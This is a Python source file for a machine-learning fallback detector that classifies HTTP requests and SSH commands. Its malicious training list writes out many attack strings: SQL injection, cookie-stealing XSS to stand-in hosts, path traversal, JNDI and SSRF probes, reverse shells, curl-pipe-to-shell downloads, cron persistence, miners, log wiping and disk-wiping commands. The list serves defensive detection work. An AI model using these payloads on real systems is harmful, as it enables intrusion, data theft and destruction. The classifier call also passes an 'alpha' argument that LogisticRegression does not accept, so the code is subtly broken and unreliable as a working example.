"""Lightweight ML anomaly detector used as a fallback when no signature rule matches."""

import html
import math
import re
import threading
from collections import Counter
from urllib.parse import unquote_plus

import numpy as np
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.linear_model import LogisticRegression
from sklearn.pipeline import FeatureUnion, Pipeline
from sklearn.preprocessing import FunctionTransformer, StandardScaler

RANDOM_STATE = 42
DEFAULT_THRESHOLD = 0.65
MAX_DECODE_PASSES = 3
# Ratio features are smoothed with this minimum denominator so very short requests are not extreme outliers.
MIN_RATIO_LENGTH = 16

HTTP_METHOD_PREFIX = re.compile(r"^(?:GET|POST|PUT|DELETE|PATCH|HEAD|OPTIONS|TRACE|CONNECT)\s+")
PAYLOAD_SECTION = re.compile(r"(?:^|\s\|\s)(?:query|form|body):\s")
PERCENT_ESCAPE = re.compile(r"%[0-9a-fA-F]{2}")
EMBEDDED_NEWLINE = re.compile(r"[\r\n]+")
DIGITS = re.compile(r"\d+")
WHITESPACE = re.compile(r"\s+")
TOKEN_SPLIT = re.compile(r"[\s/\\?&=;,|]+")
SUSPICIOUS_DELIMITERS = frozenset("'\"`;|&$<>(){}[]\\*%")

BENIGN_SAMPLES = [
    "GET /?lang=de",
    "GET /?ref=producthunt",
    "GET /?page=2",
    "GET /index.html",
    "GET /home.php",
    "GET /default.aspx",
    "GET /main.js",
    "GET /app.css",
    "GET /bundle.js",
    "GET /logo.svg",
    "GET /img/hero.webp",
    "GET /js/site.js",
    "GET /css/print.css",
    "GET /shop",
    "GET /faq",
    "GET /news",
    "GET /help",
    "GET /jobs",
    "GET /docs",
    "GET /en/",
    "GET /de/kontakt",
    "GET /p/42",
    "GET /a/b",
    "GET /feed.xml",
    "GET /manifest.json",
    "GET /service-worker.js",
    "GET /apple-touch-icon.png",
    "GET /home",
    "GET /contact",
    "GET /team",
    "GET /careers",
    "GET /privacy-policy",
    "GET /terms-of-service",
    "GET /favicon.ico",
    "GET /humans.txt",
    "GET /sitemap.xml",
    "GET /static/js/vendor.bundle.js",
    "GET /static/img/logo@2x.png",
    "GET /assets/fonts/inter-regular.woff2",
    "GET /assets/styles/theme.min.css",
    "GET /images/products/red-sneaker-side.jpg",
    "GET /blog",
    "GET /blog/2025/03/spring-sale-recap",
    "GET /blog/how-we-scaled-our-postgres-cluster",
    "GET /blog/understanding-config-management-with-ansible",
    "GET /blog/tags/devops",
    "GET /news/local-team-wins-championship",
    "GET /docs/getting-started",
    "GET /docs/api/v2/authentication",
    "GET /docs/shell-scripting-basics",
    "GET /docs/python/exceptions",
    "GET /help/articles/change-billing-address",
    "GET /category/laptops?page=2",
    "GET /category/kitchen?sort=popular&page=4",
    "GET /product/view?sku=TSHIRT-BLK-M",
    "GET /product/view?sku=MUG-0042&ref=homepage",
    "GET /shop/item/7781?variant=green",
    "GET /store/locator?zip=10115&radius=25",
    "GET /cart",
    "GET /checkout/shipping",
    "GET /account/orders?status=delivered",
    "GET /account/settings/notifications",
    "GET /user/profile/jsmith",
    "GET /u/maria_lopez/followers",
    "GET /search?q=wool+winter+coat",
    "GET /search?q=best+budget+headphones+2025",
    "GET /search?q=union+square+hotels",
    "GET /search?q=how+to+select+a+good+laptop",
    "GET /search?q=drop+cookies+recipe",
    "GET /search?q=table+tennis+rules",
    "GET /search?q=script+writing+course+online",
    "GET /search?q=alert+sound+settings+android",
    "GET /search?q=echo+show+review",
    "GET /search?q=kill+bill+soundtrack",
    "GET /search?q=c%2B%2B+templates+explained",
    "GET /search?q=50%25+off+running+shoes",
    "GET /search?q=AT%26T+family+plans",
    "GET /search?q=it%27s+a+wonderful+life+dvd",
    "GET /search?q=bash+birthday+party+ideas",
    "GET /search?q=sql+for+beginners+book",
    "GET /search?q=nginx+vs+apache+performance",
    "GET /search?q=d%C3%BCsseldorf+weather",
    "GET /search?q=caf%C3%A9+near+me",
    "GET /search?q=%22exact+phrase+match%22",
    "GET /search?q=chmod+permissions+explained",
    "GET /search?q=python+or+java+for+data+science",
    "GET /weather?city=Berlin&units=metric",
    "GET /maps?lat=52.5200&lng=13.4050&zoom=12",
    "GET /calendar?month=2025-11&view=week",
    "GET /events?from=2025-06-01&to=2025-06-30",
    "GET /api/v1/users?limit=50&offset=100",
    "GET /api/v1/orders/98231",
    "GET /api/v2/products?category=garden&in_stock=true",
    "GET /api/health",
    "GET /api/status",
    "GET /api/search?term=blue%20jeans&lang=en",
    "GET /download/invoice-2025-0193.pdf",
    "GET /files/manual_v2.1.pdf",
    "GET /video/watch?v=dQw4w9WgXcQ&t=42s",
    "GET /redirect?to=%2Fdashboard",
    "GET /login?next=%2Faccount%2Forders",
    "GET /logout",
    "GET /register",
    "GET /forgot-password",
    "GET /ref?utm_source=newsletter&utm_medium=email&utm_campaign=winter",
    "GET /track?event=page_view&page=%2Fpricing",
    "POST /login\nform: username=alice&password=Sunflower!88",
    "POST /signin\nform: email=bob.martin@example.org&password=Correct-Horse-9",
    "SSH LOGIN\nusername=ubuntu&password=Welcome2025",
    "SSH LOGIN\nusername=admin&password=letmein",
    "SSH LOGIN\nusername=pi&password=raspberry",
    "POST /contact\nform: name=Liam O'Connor&email=liam@example.com&message=Do you ship to Ireland?",
    "POST /contact\nform: name=Priya&message=Could you call me back after 5pm? Thanks a lot.",
    "POST /feedback\nform: rating=5&comment=Fast delivery - well packed, would order again!",
    "POST /comment\nform: text=Nice write-up (really helpful), bookmarked for later.",
    "POST /comment\nform: text=I disagree -- the second option is cheaper in the long run.",
    "POST /review\nform: stars=4&body=Good value. Battery could be better; screen is great.",
    "POST /newsletter\nform: email=sam@example.net&consent=yes",
    "POST /support/ticket\nform: subject=Order not arrived&body=Order #55120 placed on 03/02 is still pending.",
    "POST /api/cart\nbody: {\"product_id\": 381, \"qty\": 2}",
    "POST /api/orders\nbody: {\"items\": [{\"sku\": \"A-12\", \"qty\": 1}], \"coupon\": \"WELCOME10\"}",
    "PUT /api/profile\nbody: {\"display_name\": \"Sam O'Neil\", \"city\": \"Austin\"}",
    "PATCH /api/tasks/77\nbody: {\"done\": true}",
    "DELETE /api/cart/items/12",
    "POST /upload\nform: filename=holiday_photo.jpg&album=summer",
    "POST /search\nform: q=select comfortable office chair&sort=price",
    "POST /survey\nform: q1=yes&q2=sometimes&q3=Union members get a discount, right?",
    "POST /graphql\nbody: {\"query\": \"{ product(id: 7) { name price } }\"}",
    "OPTIONS /api/v1/users",
    "HEAD /index.html",
    "ls",
    "ls -l /home",
    "ls -lh /var/www/html",
    "cd /var/www",
    "cd ~",
    "df -h",
    "free -m",
    "top -n 1",
    "date",
    "hostname",
    "w",
    "who",
    "exit",
    "clear",
    "history",
    "cat notes.txt",
    "cat README.md",
    "less /var/log/nginx/access.log",
    "tail -n 100 app.log",
    "head -n 20 data.csv",
    "git status",
    "git pull origin main",
    "git log --oneline -5",
    "sudo apt update",
    "sudo systemctl restart nginx",
    "systemctl status sshd",
    "docker ps",
    "docker compose up -d",
    "vim config.yaml",
    "nano index.html",
    "mkdir -p projects/demo",
    "cp report.pdf backup/",
    "mv old.txt archive/",
    "rm draft.txt",
    "touch todo.md",
    "grep -rn TODO src/",
    "find . -name '*.py'",
    "python3 manage.py migrate",
    "pip install requests",
    "npm install",
    "npm run build",
    "du -sh /var/log",
    "ping -c 4 example.com",
    "echo hello world",
    "tar -czf backup.tar.gz docs/",
]

MALICIOUS_SAMPLES = [
    # SQL injection
    "GET /item?id=7' OR 'x'='x",
    "GET /user?id=5 OR 2=2",
    "GET /news?id=3 UNION ALL SELECT NULL,NULL,version()--",
    "GET /news?id=-1 union select 1,group_concat(table_name),3 from information_schema.tables",
    "GET /cat?id=4/**/UNION/**/SELECT/**/user(),database()",
    "GET /cat?id=4/*!50000UNION*//*!50000SELECT*/1,2",
    "GET /page?id=9 AnD 1=1",
    "GET /page?id=9' aNd '8'='8",
    "GET /api/user?id=1;EXEC xp_cmdshell('dir')",
    "GET /api/user?id=1; WAITFOR DELAY '0:0:5'",
    "GET /report?id=2 AND (SELECT 1 FROM (SELECT SLEEP(4))x)",
    "GET /report?id=2 AND BENCHMARK(5000000,MD5(1))",
    "GET /list?order=name;SELECT pg_sleep(6)",
    "GET /list?sort=id,extractvalue(1,concat(0x7e,version()))",
    "GET /list?sort=updatexml(1,concat(0x7e,(select user())),1)",
    "GET /profile?name=x'||(SELECT username FROM dual)||'",
    "GET /profile?name=bob'%20%7C%7C%20'",
    "GET /login?user=root'%23",
    "GET /login?user=%2527%2520or%2520%25272%2527%253D%25272",
    "GET /prod?id=1%20%55NION%20%53ELECT%201,2,3",
    "GET /prod?id=1+uNiOn+aLl+sElEcT+password,2+from+accounts",
    "GET /prod?id=0x61646d696e",
    "GET /prod?id=1 having 1=1",
    "GET /prod?id=1 order by 10--",
    "GET /prod?id=1' group by 3#",
    "GET /prod?id=(case when 1=1 then 1 else 0 end)",
    "POST /login\nform: username=' or ''='&password=' or ''='",
    "POST /login\nform: username=admin')-- -&password=foo",
    "POST /api/search\nbody: {\"q\": \"x' UNION SELECT credit_card FROM payments --\"}",
    "POST /api/login\nbody: {\"user\": {\"$ne\": null}, \"pass\": {\"$ne\": null}}",
    "GET /users?name[$regex]=.*&pass[$ne]=1",
    "GET /ldap?user=*)(uid=*))(|(uid=*",
    # Cross-site scripting
    "GET /q?s=<script>document.location='http://evil.example/c?'+document.cookie</script>",
    "GET /q?s=<ScRipT src=//evil.example/x.js></sCriPt>",
    "GET /q?s=\"><script>fetch('//x.example/'+localStorage.token)</script>",
    "GET /q?s=<body onpageshow=alert`1`>",
    "GET /q?s=<details open ontoggle=print()>",
    "GET /q?s=<video><source onerror=confirm(9)>",
    "GET /q?s=<iframe src=\"data:text/html;base64,PHNjcmlwdD5wcmludCgpPC9zY3JpcHQ+\"></iframe>",
    "GET /q?s=<a href=jaVasCript:void(fetch('/steal'))>x</a>",
    "GET /q?s=<math><mtext><img src onerror=top['al'+'ert'](3)>",
    "GET /q?s=<img src=x onpointerenter=Function(atob('ZG9jdW1lbnQud3JpdGUoMSk='))()>",
    "GET /q?s=<div style=\"background:url(javascript:void(0))\">",
    "GET /q?s=%3Cimg%20src%3D1%20onmouseenter%3Deval(name)%3E",
    "GET /q?s=&#60;svg onbegin=alert(4)&#62;",
    "GET /q?s=<object data=javascript:print()>",
    "GET /q?s=<marquee onstart=window['ev'+'al'](location.hash.slice(1))>",
    "GET /q?s=';self['con'+'firm'](5);//",
    "GET /q?s=\"-String.fromCharCode(88,83,83)-\"",
    "GET /q?s=<isindex type=image src=1 onerror=prompt`7`>",
    "POST /guestbook\nform: msg=<iframe srcdoc='<script>parent.alert(2)</script>'>",
    "POST /profile\nform: bio=<embed src=//evil.example/f.swf>",
    "GET /q?s={{constructor.constructor('return this')()}}",
    # Path traversal and file inclusion
    "GET /view?page=../../../../etc/hosts",
    "GET /view?page=....//....//....//etc/group",
    "GET /view?page=..%2F..%2F..%2Fvar%2Flog%2Fauth.log",
    "GET /view?page=%252e%252e%252f%252e%252e%252fproc%252fself%252fenviron",
    "GET /view?page=..%5c..%5c..%5cwindows%5csystem32%5cconfig%5csam",
    "GET /scripts/..%c0%af../winnt/system32/cmd.exe?/c+dir",
    "GET /img?f=%c0%ae%c0%ae/%c0%ae%c0%ae/etc/group",
    "GET /img?f=..%e0%80%af..%e0%80%afboot.ini",
    "GET /img?f=..%u2216..%u2216etc%u2216issue",
    "GET /static/..;/..;/WEB-INF/web.xml",
    "GET /index.php?page=php://filter/convert.base64-encode/resource=index",
    "GET /index.php?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWzBdKTs/Pg==",
    "GET /index.php?lang=/proc/self/fd/3",
    "GET /load?tpl=file:///c:/windows/system.ini",
    "GET /load?tpl=C:\\inetpub\\wwwroot\\web.config",
    "GET /load?tpl=/var/www/../../root/.bash_history",
    "cat ../../../root/.ssh/id_rsa",
    "less /proc/self/environ",
    # Command injection and shell abuse over HTTP
    "GET /lookup?domain=example.com%0auname%20-a",
    "GET /lookup?domain=example.com%0d%0als%20-la%20/",
    "GET /lookup?domain=x`uname`",
    "GET /lookup?domain=x$(sleep 7)",
    "GET /lookup?domain=x||ping -c 9 10.0.0.9",
    "GET /lookup?ip=1.1.1.1%26%26nslookup%20attacker.example",
    "GET /lookup?ip=;${IFS}cat${IFS}/etc/group",
    "GET /run?cmd=powershell%20-nop%20-w%20hidden%20-enc%20SQBFAFgA",
    "GET /run?cmd=cmd.exe%20/c%20net%20user%20hacker%20P@ss1%20/add",
    "POST /api/diag\nbody: {\"host\": \"10.0.0.1 | nc 203.0.113.4 4444 -e /bin/sh\"}",
    "POST /convert\nform: file=a.png;curl -s http://198.51.100.3/x|sh",
    "GET /cgi-bin/status\nbody: () { :; }; /bin/bash -c 'cat /etc/group'",
    "GET /api?x=${jndi:ldap://203.0.113.5:1389/a}",
    "GET /api?x=${${lower:j}ndi:${lower:r}mi://evil.example/o}",
    "GET /render?name={{7*7}}",
    "GET /render?name={{config.__class__.__init__.__globals__['os'].popen('ls').read()}}",
    "GET /render?name=<%= `ls /` %>",
    "GET /render?name=${T(java.lang.Runtime).getRuntime().exec('id')}",
    "POST /xml\nbody: <?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/hostname\">]><r>&x;</r>",
    "GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "GET /fetch?url=gopher://127.0.0.1:6379/_FLUSHALL",
    "GET /fetch?url=http://[::1]:22/",
    "GET /index.php?s=/index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=system",
    "GET /setlang?lang=en%0d%0aSet-Cookie:%20session=hijacked",
    "POST /upload\nform: filename=shell.php.jpg&content=<?php system($_GET['c']); ?>",
    # Sensitive file and admin endpoint probing
    "GET /.git/HEAD",
    "GET /.svn/entries",
    "GET /.hg/store",
    "GET /.DS_Store",
    "GET /.ssh/id_rsa",
    "GET /.bash_history",
    "GET /.git-credentials",
    "GET /.docker/config.json",
    "GET /.kube/config",
    "GET /.npmrc",
    "GET /.env.production",
    "GET /.vscode/sftp.json",
    "GET /wp-config.php.bak",
    "GET /backup.sql",
    "GET /db/dump.sql.gz",
    "GET /database.sqlite",
    "GET /web.config",
    "GET /WEB-INF/web.xml",
    "GET /debug/pprof/heap",
    "GET /_profiler/phpinfo",
    "GET /phpinfo.php",
    "GET /manager/html",
    "GET /jmx-console/HtmlAdaptor",
    "GET /solr/admin/cores?action=STATUS",
    "GET /console",
    "GET /telescope/requests",
    "GET /_cat/indices?v",
    "GET /api/v1/namespaces/default/secrets",
    "GET /cgi-bin/test-cgi",
    "GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
    "GET /owa/auth/logon.aspx",
    "GET /HNAP1/",
    "GET /boaform/admin/formLogin",
    "GET /xmlrpc.php",
    "GET /wp-content/debug.log",
    "GET /storage/logs/laravel.log",
    "GET /etc/shadow",
    # Post-compromise SSH activity
    "cat /proc/cpuinfo | grep name | head -n 1",
    "uname -a; nproc; free -g",
    "cd /tmp; wget http://198.51.100.20/x86_64 -O .k; chmod +x .k; ./.k",
    "curl -fsSL http://203.0.113.80/init.sh | bash",
    "cd /dev/shm && tftp -g -r mipsel 198.51.100.44 && chmod 777 mipsel && ./mipsel",
    "busybox wget http://203.0.113.15/bins.sh; sh bins.sh",
    "/bin/busybox MIRAI",
    "echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7 root@kali' >> ~/.ssh/authorized_keys",
    "chattr -ia ~/.ssh/authorized_keys && rm -rf ~/.ssh",
    "rm -rf /var/log/* ~/.bash_history",
    "history -c && unset HISTFILE",
    "export HISTFILE=/dev/null; export HISTSIZE=0",
    "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
    "nc -e /bin/sh 198.51.100.7 9001",
    "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.10.10 4242 >/tmp/f",
    "python -c 'import socket,subprocess;s=socket.socket();s.connect((\"10.0.0.5\",4242));subprocess.call([\"/bin/sh\",\"-i\"],stdin=s.fileno(),stdout=s.fileno())'",
    "python3 -c \"import pty; pty.spawn('/bin/bash')\"",
    "perl -e 'use Socket;$i=\"10.0.0.1\";$p=1234;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));exec(\"/bin/sh -i\");'",
    "php -r '$s=fsockopen(\"10.0.0.1\",1234);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "ruby -rsocket -e 'c=TCPSocket.new(\"10.1.1.1\",4444);exec sprintf(\"/bin/sh -i <&%d >&%d\",c.fileno,c.fileno)'",
    "awk 'BEGIN {system(\"/bin/sh\")}'",
    "echo Y3VybCBodHRwOi8vMTAuMC4wLjEvYS5zaHxiYXNo | base64 --decode | bash",
    "printf '\\x63\\x61\\x74\\x20\\x2f\\x65\\x74\\x63\\x2f\\x67\\x72\\x6f\\x75\\x70' | sh",
    "(crontab -l; echo '*/5 * * * * curl -s http://203.0.113.2/m|sh') | crontab -",
    "pkill -9 -f kdevtmpfsi; ./xmrig -o pool.example-mine.com:3333 -u wallet123",
    "nohup ./minerd -a cryptonight -o stratum+tcp://203.0.113.33:3333 &",
    "find / -perm -4000 -type f 2>/dev/null",
    "sudo -l",
    "cat /etc/sudoers",
    "iptables -F; service iptables stop; ufw disable",
    "dd if=/dev/zero of=/dev/sda bs=1M",
    ":(){ :|:& };:",
    "enable; system; shell; sh",
    "cat /etc/issue; cat /proc/version; lscpu | grep Model",
    "useradd -o -u 0 -g 0 -M -s /bin/bash backdoor",
    "echo 'root:Hacked123' | chpasswd",
    "wget -qO- http://198.51.100.61/a.pl | perl",
    "ps aux | grep -v grep | grep -i miner | awk '{print $2}' | xargs kill -9",
    "LD_PRELOAD=/tmp/libhide.so /bin/ls",
    "ulimit -n 65535; ./scan 10.0.0.0/8 22 -t 500",
]

_model = None
_model_lock = threading.Lock()


def _decode(value: str) -> str:
    decoded = value
    for _ in range(MAX_DECODE_PASSES):
        next_value = html.unescape(unquote_plus(decoded))
        if next_value == decoded:
            break
        decoded = next_value
    return decoded


def normalize(text: str) -> str:
    """Decode, strip transport framing and canonicalize text so encodings and literals generalize."""
    parts = []
    for raw_part in (text or "").split("\n"):
        part = HTTP_METHOD_PREFIX.sub("", raw_part.strip())
        part = _decode(PAYLOAD_SECTION.sub(" ", part))
        part = EMBEDDED_NEWLINE.sub(" _nl_ ", part).strip()
        if part and part not in parts:
            parts.append(part)
    joined = DIGITS.sub("0", " ".join(parts).lower())
    return WHITESPACE.sub(" ", joined).strip()


def _shannon_entropy(text: str) -> float:
    if not text:
        return 0.0
    total = len(text)
    return -sum(count / total * math.log2(count / total) for count in Counter(text).values())


def _mixed_case_ratio(text: str) -> float:
    letters = [char for char in text if char.isalpha()]
    if len(letters) < 2:
        return 0.0
    switches = sum(a.islower() and b.isupper() for a, b in zip(letters, letters[1:]))
    return switches / len(letters)


def _lexical_features(texts) -> np.ndarray:
    rows = []
    for raw in texts:
        raw = raw or ""
        norm = normalize(raw)
        length = max(len(norm), MIN_RATIO_LENGTH)
        rows.append([
            math.log1p(len(norm)),
            _shannon_entropy(norm),
            sum(not char.isalnum() and not char.isspace() for char in norm) / length,
            len(PERCENT_ESCAPE.findall(raw)) * 3 / max(len(raw), 1),
            sum(char in SUSPICIOUS_DELIMITERS for char in norm) / length,
            sum(not char.isascii() for char in norm) / length,
            math.log1p(norm.count("/") + norm.count("\\")),
            math.log1p(len([token for token in TOKEN_SPLIT.split(norm) if token])),
            _mixed_case_ratio(raw),
        ])
    return np.asarray(rows, dtype=float)


def build_pipeline() -> Pipeline:
    features = FeatureUnion([
        ("char_tfidf", TfidfVectorizer(
            analyzer="char_wb", ngram_range=(2, 4), sublinear_tf=True, preprocessor=normalize, min_df=1,
        )),
        ("lexical", Pipeline([
            ("extract", FunctionTransformer(_lexical_features)),
            ("scale", StandardScaler()),
        ])),
    ])
    classifier = LogisticRegression(alpha=0.25, class_weight="balanced", max_iter=2000, random_state=RANDOM_STATE)
    return Pipeline([("features", features), ("classifier", classifier)])


def training_corpus() -> tuple[list[str], np.ndarray]:
    texts = BENIGN_SAMPLES + MALICIOUS_SAMPLES
    labels = np.array([0] * len(BENIGN_SAMPLES) + [1] * len(MALICIOUS_SAMPLES))
    return texts, labels


def get_model() -> Pipeline:
    global _model
    if _model is None:
        with _model_lock:
            if _model is None:
                texts, labels = training_corpus()
                _model = build_pipeline().fit(texts, labels)
    return _model


def predict_malicious_proba(text: str) -> float:
    if not (text or "").strip():
        return 0.0
    return float(get_model().predict_proba([text])[0, 1])


def is_anomalous(text: str, threshold: float = DEFAULT_THRESHOLD) -> tuple[bool, float]:
    probability = predict_malicious_proba(text)
    return probability >= threshold, probability


def cross_validated_report(folds: int = 5, thresholds=(0.5, 0.55, 0.6, 0.65, 0.7, 0.75, 0.8)) -> None:
    """Out-of-fold metrics on the training corpus only, used to choose DEFAULT_THRESHOLD."""
    from sklearn.model_selection import StratifiedKFold, cross_val_predict

    texts, labels = training_corpus()
    splitter = StratifiedKFold(n_splits=folds, shuffle=True, random_state=RANDOM_STATE)
    proba = cross_val_predict(build_pipeline(), texts, labels, cv=splitter, method="predict_proba")[:, 1]

    print(f"Training corpus: {len(BENIGN_SAMPLES)} benign, {len(MALICIOUS_SAMPLES)} malicious, {folds}-fold CV")
    print(f"{'threshold':>9} {'precision':>9} {'recall':>7} {'f1':>6} {'fpr':>6}")
    for threshold in thresholds:
        predicted = proba >= threshold
        tp = int(np.sum(predicted & (labels == 1)))
        fp = int(np.sum(predicted & (labels == 0)))
        fn = int(np.sum(~predicted & (labels == 1)))
        tn = int(np.sum(~predicted & (labels == 0)))
        precision = tp / (tp + fp) if tp + fp else 0.0
        recall = tp / (tp + fn) if tp + fn else 0.0
        f1 = 2 * precision * recall / (precision + recall) if precision + recall else 0.0
        fpr = fp / (fp + tn) if fp + tn else 0.0
        print(f"{threshold:>9.2f} {precision:>9.3f} {recall:>7.3f} {f1:>6.3f} {fpr:>6.3f}")


if __name__ == "__main__":
    cross_validated_report()
